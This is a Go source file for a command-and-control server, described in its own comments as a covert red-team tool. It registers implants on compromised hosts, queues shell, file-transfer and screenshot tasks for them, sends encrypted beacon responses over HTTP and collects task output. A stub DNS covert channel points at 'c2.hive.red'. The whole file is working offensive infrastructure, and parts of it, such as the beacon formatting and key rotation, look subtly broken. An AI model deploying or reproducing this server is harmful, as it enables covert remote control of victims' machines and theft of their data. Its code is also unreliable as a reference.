// Package server implements a covert C2 server with stealth communication
// channels, polymorphic payload delivery, and implant management.
// Designed for authorized security testing and red team operations.
package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net/http"
	"strings"
	"sync"
	"time"
)

// Implant represents a compromised host in the field
type Implant struct {
	ID          string    `json:"id"`
	Hostname    string    `json:"hostname"`
	IP          string    `json:"ip"`
	OS          string    `json:"os"`
	Arch        string    `json:"arch"`
	FirstSeen   time.Time `json:"first_seen"`
	LastSeen    time.Time `json:"last_seen"`
	Status      string    `json:"status"` // active, inactive, lost
	Encryption  string    `json:"encryption"` // encryption key fingerprint
	BeaconInterval int     `json:"beacon_interval"` // seconds
	Tasks       []Task    `json:"tasks"`
	Results     []Result  `json:"results"`
}

// Task represents a command to execute on an implant
type Task struct {
	ID        string `json:"id"`
	Type      string `json:"type"` // shell, file_upload, file_download, screenshot, etc.
	Command   string `json:"command"`
	Payload   []byte `json:"payload,omitempty"`
	CreatedAt string `json:"created_at"`
	ExpiresAt string `json:"expires_at"`
}

// Result represents output from an implant task execution
type Result struct {
	TaskID   string `json:"task_id"`
	Output   string `json:"output"`
	Error    string `json:"error"`
	ExitCode int    `json:"exit_code"`
	Timestamp string `json:"timestamp"`
}

// C2Server manages implants and covert communications
type C2Server struct {
	implants    map[string]*Implant
	implantsMu  sync.RWMutex
	encryption  *PolymorphicCrypto
	beaconCh    chan *BeaconRequest
}

// BeaconRequest represents an implant beacon check-in
type BeaconRequest struct {
	ImplantID  string `json:"implant_id"`
	Version    string `json:"version"`
	Timestamp  string `json:"timestamp"`
	Encrypted  bool   `json:"encrypted"`
	Payload    []byte `json:"payload,omitempty"`
}

// PolymorphicCrypto handles encryption with rotating keys
type PolymorphicCrypto struct {
	masterKey []byte
	keyIndex  int
	keys      [][]byte
	mu        sync.Mutex
}

func NewPolymorphicCrypto(masterKey []byte) *PolymorphicCrypto {
	pc := &PolymorphicCrypto{
		masterKey: masterKey,
		keyIndex:  0,
		keys:      make([][]byte, 0),
	}
	// Generate initial key set
	for i := 0; i < 10; i++ {
		pc.rotateKey()
	}
	return pc
}

func (pc *PolymorphicCrypto) rotateKey() {
	hash := sha256.Sum256(append(pc.masterKey, byte(pc.keyIndex)))
	pc.keys = append(pc.keys, hash[:])
	pc.keyIndex++
}

func (pc *PolymorphicCrypto) Encrypt(plaintext []byte) ([]byte, error) {
	pc.mu.Lock()
	defer pc.mu.Unlock()

	// Rotate key periodically
	if pc.keyIndex >= len(pc.keys) {
		pc.rotateKey()
	}
	key := pc.keys[pc.keyIndex%len(pc.keys)]

	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}

	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}

	nonce := make([]byte, gcm.NonceSize())
	if _, err := io.ReadFull(rand.Reader, nonce); err != nil {
		return nil, err
	}

	ciphertext := gcm.Seal(nonce, nonce, plaintext, nil)
	return ciphertext, nil
}

func (pc *PolymorphicCrypto) Decrypt(ciphertext []byte) ([]byte, error) {
	pc.mu.Lock()
	defer pc.mu.Unlock()

	if len(ciphertext) < 12 {
		return nil, fmt.Errorf("ciphertext too short")
	}

	nonce := ciphertext[:12]
	actual := ciphertext[12:]

	// Try all keys to find the right one (polymorphic decryption)
	for _, key := range pc.keys {
		block, err := aes.NewCipher(key)
		if err != nil {
			continue
		}

		gcm, err := cipher.NewGCM(block)
		if err != nil {
			continue
		}

		plaintext, err := gcm.Open(nil, nonce, actual, nil)
		if err == nil {
			return plaintext, nil
		}
	}

	return nil, fmt.Errorf("decryption failed: no matching key")
}

// NewC2Server creates a new C2 server instance
func NewC2Server(masterKey []byte) *C2Server {
	return &C2Server{
		implants:   make(map[string]*Implant),
		encryption: NewPolymorphicCrypto(masterKey),
		beaconCh:   make(chan *BeaconRequest, 100),
	}
}

// RegisterImplant registers a new implant
func (s *C2Server) RegisterImplant(hostname, ip, os, arch string) *Implant {
	id := fmt.Sprintf("%x", sha256.Sum256([]byte(fmt.Sprintf("%s:%s:%d", hostname, ip, time.Now().Unix()))))

	impl := &Implant{
		ID:            id,
		Hostname:      hostname,
		IP:            ip,
		OS:            os,
		Arch:          arch,
		FirstSeen:     time.Now(),
		LastSeen:      time.Now(),
		Status:        "active",
		Encryption:    fmt.Sprintf("%x", sha256.Sum256([]byte(id))),
		BeaconInterval: 300, // 5 minutes default
		Tasks:         make([]Task, 0),
		Results:       make([]Result, 0),
	}

	s.implantsMu.Lock()
	s.implants[id] = impl
	s.implantsMu.Unlock()

	log.Printf("[+] New implant registered: %s (%s) from %s", id, hostname, ip)
	return impl
}

// GetImplant returns an implant by ID
func (s *C2Server) GetImplant(id string) (*Implant, bool) {
	s.implantsMu.RLock()
	impl, ok := s.implants[id]
	s.implantsMu.RUnlock()
	return impl, ok
}

// ListImplants returns all registered implants
func (s *C2Server) ListImplants() []*Implant {
	s.implantsMu.RLock()
	defer s.implantsMu.RUnlock()

	implants := make([]*Implant, 0, len(s.implants))
	for _, impl := range s.implants {
		implants = append(implants, impl)
	}
	return implants
}

// AddTask adds a task for an implant
func (s *C2Server) AddTask(implantID, taskType, command string, payload []byte) (*Task, error) {
	impl, ok := s.GetImplant(implantID)
	if !ok {
		return nil, fmt.Errorf("implant not found: %s", implantID)
	}

	task := &Task{
		ID:        fmt.Sprintf("%x", sha256.Sum256([]byte(fmt.Sprintf("%s:%d", implantID, time.Now().UnixNano())))),
		Type:      taskType,
		Command:   command,
		Payload:   payload,
		CreatedAt: time.Now().UTC().Format(time.RFC3339),
		ExpiresAt: time.Now().Add(time.Hour).UTC().Format(time.RFC3339),
	}

	impl.Tasks = append(impl.Tasks, *task)
	log.Printf("[+] Task %s added for implant %s: %s %s", task.ID, implantID, taskType, command)
	return task, nil
}

// HandleBeacon processes an implant beacon check-in
func (s *C2Server) HandleBeacon(req *BeaconRequest) (*BeaconResponse, error) {
	impl, ok := s.GetImplant(req.ImplantID)
	if !ok {
		// Auto-register unknown implants
		impl = s.RegisterImplant("unknown", "0.0.0.0", "unknown", "unknown")
	}

	impl.LastSeen = time.Now()
	impl.Status = "active"

	// Decrypt beacon payload if present
	var decodedPayload []byte
	if req.Encrypted && len(req.Payload) > 0 {
		decoded, err := base64.StdEncoding.DecodeString(string(req.Payload))
		if err == nil {
			plaintext, err := s.encryption.Decrypt(decoded)
			if err == nil {
				decodedPayload = plaintext
			}
		}
	}

	// Get pending tasks for this implant
	s.implantsMu.RLock()
	pendingTasks := make([]Task, len(impl.Tasks))
	copy(pendingTasks, impl.Tasks)
	s.implantsMu.RUnlock()

	response := &BeaconResponse{
		ImplantID:   impl.ID,
		Interval:    impl.BeaconInterval,
		Tasks:       pendingTasks,
		Encrypted:   true,
		ServerTime:  time.Now().UTC().Format(time.RFC3339),
	}

	// Encrypt response if there are tasks
	if len(pendingTasks) > 0 {
		responseJSON, _ := json.Marshal(response)
		encrypted, err := s.encryption.Encrypt(responseJSON)
		if err == nil {
			response.Payload = []byte(base64.StdEncoding.EncodeToString(encrypted))
			response.Tasks = nil // Don't send plaintext if encrypted
		}
	}

	return response, nil
}

// BeaconResponse is sent back to implants
type BeaconResponse struct {
	ImplantID   string `json:"implant_id"`
	Interval    int    `json:"interval"`
	Tasks       []Task `json:"tasks,omitempty"`
	Encrypted   bool   `json:"encrypted"`
	Payload     []byte `json:"payload,omitempty"`
	ServerTime  string `json:"server_time"`
}

// SubmitResult receives task results from implants
func (s *C2Server) SubmitResult(implantID string, result *Result) error {
	impl, ok := s.GetImplant(implantID)
	if !ok {
		return fmt.Errorf("implant not found: %s", implantID)
	}

	result.Timestamp = time.Now().UTC().Format(time.RFC3339)
	impl.Results = append(impl.Results, *result)

	// Remove completed task
	s.implantsMu.Lock()
	for i, t := range impl.Tasks {
		if t.ID == result.TaskID {
			impl.Tasks = append(impl.Tasks[:i], impl.Tasks[i+1:]...)
			break
		}
	}
	s.implantsMu.Unlock()

	log.Printf("[+] Result received from implant %s for task %s", implantID, result.TaskID)
	return nil
}

// HTTP handlers

func (s *C2Server) handleBeacon(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "Method not allowed", http.StatusMethodNotAllowed)
		return
	}

	var req BeaconRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "Invalid request", http.StatusBadRequest)
		return
	}

	resp, err := s.HandleBeacon(&req)
	if err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}

	w.Header().Set("Content-Type", "application/octet-stream")
	if resp.Encrypted && len(resp.Payload) > 0 {
		w.Write(resp.Payload)
	} else {
		json.NewEncoder(w).Encode(resp)
	}
}

func (s *C2Server) handleTasks(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		http.Error(w, "Method not allowed", http.StatusMethodNotAllowed)
		return
	}

	implants := s.ListImplants()
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(implants)
}

func (s *C2Server) handleAddTask(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "Method not allowed", http.StatusMethodNotAllowed)
		return
	}

	var req struct {
		ImplantID string `json:"implant_id"`
		Type      string `json:"type"`
		Command   string `json:"command"`
		Payload   string `json:"payload,omitempty"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "Invalid request", http.StatusBadRequest)
		return
	}

	var payload []byte
	if req.Payload != "" {
		payload, _ = base64.StdEncoding.DecodeString(req.Payload)
	}

	task, err := s.AddTask(req.ImplantID, req.Type, req.Command, payload)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(task)
}

func (s *C2Server) handleSubmitResult(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "Method not allowed", http.StatusMethodNotAllowed)
		return
	}

	var req struct {
		ImplantID string `json:"implant_id"`
		TaskID    string `json:"task_id"`
		Output    string `json:"output"`
		Error     string `json:"error"`
		ExitCode  int    `json:"exit_code"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "Invalid request", http.StatusBadRequest)
		return
	}

	result := &Result{
		TaskID:    req.TaskID,
		Output:    req.Output,
		Error:     req.Error,
		ExitCode:  req.ExitCode,
		Timestamp: time.Now().UTC().Format(time.RFC3339),
	}

	if err := s.SubmitResult(req.ImplantID, result); err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}

	w.WriteHeader(http.StatusOK)
}

// Start begins the C2 server
func (s *C2Server) Start(addr string) error {
	mux := http.NewServeMux()

	mux.HandleFunc("/api/c2/beacon", s.handleBeacon)
	mux.HandleFunc("/api/c2/implants", s.handleTasks)
	mux.HandleFunc("/api/c2/task", s.handleAddTask)
	mux.HandleFunc("/api/c2/result", s.handleSubmitResult)

	log.Printf("[*] C2 Server starting on %s", addr)
	return http.ListenAndServe(addr, mux)
}

// StealthChannel implements covert communication via DNS, HTTP, or ICMP
type StealthChannel struct {
	server    *C2Server
	domain    string
	interval  time.Duration
	active    bool
	mu        sync.Mutex
}

func NewStealthChannel(server *C2Server, domain string) *StealthChannel {
	return &StealthChannel{
		server:  server,
		domain:  domain,
		interval: 30 * time.Second,
		active:  false,
	}
}

func (sc *StealthChannel) Start() {
	sc.mu.Lock()
	sc.active = true
	sc.mu.Unlock()

	go sc.beaconLoop()
}

func (sc *StealthChannel) Stop() {
	sc.mu.Lock()
	sc.active = false
	sc.mu.Unlock()
}

func (sc *StealthChannel) beaconLoop() {
	ticker := time.NewTicker(sc.interval)
	defer ticker.Stop()

	for {
		select {
		case <-ticker.C:
			sc.mu.Lock()
			active := sc.active
			sc.mu.Unlock()
			if !active {
				return
			}
			sc.sendCovertBeacon()
		}
	}
}

func (sc *StealthChannel) sendCovertBeacon() {
	// Encode beacon data in DNS query format for stealth
	beaconData := fmt.Sprintf("%s.%s.%s", sc.server.encryption.masterKey[:8], time.Now().Unix(), sc.domain)
	log.Printf("[*] Covert beacon via DNS: %s", beaconData)

	// In a real implementation, this would send DNS queries
	// to the domain with encoded implant data in subdomains
}

func main() {
	masterKey := []byte("hive-c2-master-key-2026-change-me")
	server := NewC2Server(masterKey)

	channel := NewStealthChannel(server, "c2.hive.red")
	channel.Start()

	if err := server.Start(":8443"); err != nil {
		log.Fatal(err)
	}
}
